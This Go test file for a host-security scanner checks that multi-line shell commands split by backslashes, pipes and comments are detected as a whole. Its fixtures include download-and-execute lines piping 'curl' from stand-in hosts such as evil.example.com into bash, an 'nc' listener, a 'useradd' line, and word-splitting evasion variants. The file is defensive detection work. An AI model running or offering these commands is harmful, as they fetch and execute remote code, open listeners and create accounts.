/*
©AngelaMos | 2026
helpers_test.go

Helpers for the scanner tests, and tests for commands over several lines

The plant functions build a small system in an empty directory. plantFile
dates its files to 2020, because a new unit or generator is a finding by
itself. assertTitles compares the whole list, so one too many fails as well.

Tests:
  A command split by a backslash or a pipe is judged as a whole
  A comment ends with its line, and || joins no lines
  Lines that say as much as the whole command stay findings of their own

Connects to:
  shell.go, helpers.go - the code under test
  systemd_test.go - has testdataDir(), where assertFixture() reads
*/

package scanner

import (
	"os"
	"path/filepath"
	"slices"
	"testing"
	"time"

	"github.com/CarterPerez-dev/sentinel/pkg/types"
)

const downloadExec = "curl http://evil.example.com/x | bash"

var longAgo = time.Date(2020, time.January, 1, 0, 0, 0, 0, time.UTC)

func writeTestFile(t *testing.T, path, content string) {
	t.Helper()
	if err := os.WriteFile(
		path, []byte(content), 0o600,
	); err != nil {
		t.Fatalf("writing test file %s: %v", path, err)
	}
}

func plantFile(t *testing.T, tree, path, content string) {
	t.Helper()
	full := plantParent(t, tree, path)
	writeTestFile(t, full, content)
	if err := os.Chtimes(full, longAgo, longAgo); err != nil {
		t.Fatal(err)
	}
}

func plantWritable(t *testing.T, tree, path string) {
	t.Helper()
	plantFile(t, tree, path, "#!/bin/sh\nexit 0\n")
	if err := os.Chmod( //nolint:gosec
		filepath.Join(tree, path), 0o666,
	); err != nil {
		t.Fatal(err)
	}
}

func plantLink(t *testing.T, tree, path, target string) {
	t.Helper()
	if err := os.Symlink(
		target, plantParent(t, tree, path),
	); err != nil {
		t.Fatal(err)
	}
}

func plantParent(t *testing.T, tree, path string) string {
	t.Helper()
	full := filepath.Join(tree, path)
	if err := os.MkdirAll(filepath.Dir(full), 0o750); err != nil {
		t.Fatal(err)
	}
	return full
}

func openRoot(t *testing.T, dir string) *Root {
	t.Helper()
	root, err := OpenRoot(dir)
	if err != nil {
		t.Fatal(err)
	}
	return root
}

func scanTree(
	t *testing.T, s Scanner, tree string,
) []types.Finding {
	t.Helper()
	return s.Scan(openRoot(t, tree))
}

func assertFixture(
	t *testing.T, s Scanner, path, fixture string, want ...string,
) {
	t.Helper()
	content, err := os.ReadFile( //nolint:gosec
		filepath.Join(testdataDir(), fixture),
	)
	if err != nil {
		t.Fatal(err)
	}

	tree := t.TempDir()
	plantFile(t, tree, path, string(content))
	assertTitles(t, scanTree(t, s, tree), want...)
}

func assertTitles(
	t *testing.T, findings []types.Finding, want ...string,
) {
	t.Helper()
	var got []string
	for _, f := range findings {
		got = append(got, f.Severity.Label()+" "+f.Title)
	}
	if !slices.Equal(got, want) {
		t.Errorf("findings = %q, want %q", got, want)
	}
}

func TestScanFileForPatterns_ContinuedLines(t *testing.T) {
	const (
		download = "HIGH download-and-execute chain: "
		listener = "MEDIUM network tool invocation: nc -l 4444"
	)

	tests := []struct {
		name   string
		script string
		want   []string
	}{
		{
			name:   "rest of the command on the next line",
			script: "curl http://c2/x \\\n| bash\n",
			want:   []string{download + "curl http://c2/x | bash"},
		},
		{
			name:   "words split in two",
			script: "cu\\\nrl http://c2/x | ba\\\nsh\n",
			want:   []string{download + "curl http://c2/x | bash"},
		},
		{
			name:   "next line that begins with a hash sign",
			script: "curl http://c2/x\\\n#a | bash\n",
			want:   []string{download + "curl http://c2/x#a | bash"},
		},
		{
			name:   "hash sign inside quotes",
			script: "curl -H 'A: #' http://c2/x \\\n| bash\n",
			want: []string{
				download + "curl -H 'A: #' http://c2/x | bash",
			},
		},
		{
			name:   "pipe at the end of a line",
			script: "curl http://c2/x |\nbash\n",
			want:   []string{download + "curl http://c2/x | bash"},
		},
		{
			name:   "pipe on a line of its own",
			script: "curl http://c2/x \\\n|\nbash\n",
			want:   []string{download + "curl http://c2/x | bash"},
		},
		{
			name:   "pipe for output and errors at the end of a line",
			script: "curl http://c2/x |&\nbash\n",
			want:   []string{download + "curl http://c2/x |& bash"},
		},
		{
			name:   "comment on the same line as the pipe",
			script: "curl http://c2/x | # get | run |\nbash\n",
			want:   []string{download + "curl http://c2/x | bash"},
		},
		{
			name:   "blank line and comment after a pipe",
			script: "curl http://c2/x |\n\n  # run it\nbash\n",
			want:   []string{download + "curl http://c2/x | bash"},
		},
		{
			name:   "blank line with a backslash after a pipe",
			script: "curl http://c2/x |\n  \\\n# run it\nbash\n",
			want:   []string{download + "curl http://c2/x | bash"},
		},
		{
			name:   "command after a comment that ends in a backslash",
			script: "# note \\\nnc -l 4444\n",
			want:   []string{listener},
		},
		{
			name:   "command after a trailing comment with a backslash",
			script: "true # note\\\nnc -l 4444\n",
			want:   []string{listener},
		},
		{
			name:   "command after a comment in a continued command",
			script: "true \\\n# note\\\nnc -l 4444\n",
			want:   []string{listener},
		},
		{
			name:   "command after a blank line in a continued command",
			script: "echo a\\\n\nnc -l 4444\n",
			want:   []string{listener},
		},
		{
			name:   "command after an escaped backslash",
			script: "mkfifo /run/a\\\\\nnc -l 4444\n",
			want:   []string{listener},
		},
		{
			name:   "option commented out in a continued command",
			script: "run \\\n  # -v /tmp/x:/x \\\n  image\n",
		},
		{
			name:   "comment after a backslash without a blank",
			script: "run\\\n  # -v /tmp/x:/x \\\n  image\n",
		},
		{
			name:   "command that only runs when the one before fails",
			script: "command -v curl ||\nsh /usr/lib/app/fetch\n",
			want: []string{
				"MEDIUM network tool invocation: command -v curl ||",
			},
		},
		{
			name:   "comment in front of a command for that case",
			script: "command -v curl || # none\nsh /usr/lib/app/fetch\n",
			want: []string{
				"MEDIUM network tool invocation: " +
					"command -v curl || # none",
			},
		},
		{
			name: "lines that say as much as the whole command",
			script: "docker run \\\n  -v /tmp/a:/a \\\n" +
				"  -v /tmp/b:/b \\\n  image\n",
			want: []string{
				"MEDIUM temporary directory reference: -v /tmp/a:/a \\",
				"MEDIUM temporary directory reference: -v /tmp/b:/b \\",
			},
		},
		{
			name:   "worst line in front",
			script: "useradd x \\\n  -d /tmp/x\n",
			want: []string{
				"HIGH account creation/modification: useradd x \\",
				"MEDIUM temporary directory reference: -d /tmp/x",
			},
		},
		{
			name:   "file that ends in a backslash",
			script: "nc -l 4444 \\",
			want:   []string{listener + " \\"},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(t, tree, "/x", tt.script)

			var got []string
			for _, f := range ScanFileForPatterns(
				openRoot(t, tree), "/x", "", "",
			) {
				got = append(
					got,
					f.Severity.Label()+" "+f.Title+": "+f.Evidence,
				)
			}
			if !slices.Equal(got, tt.want) {
				t.Errorf("findings = %q, want %q", got, tt.want)
			}
		})
	}
}
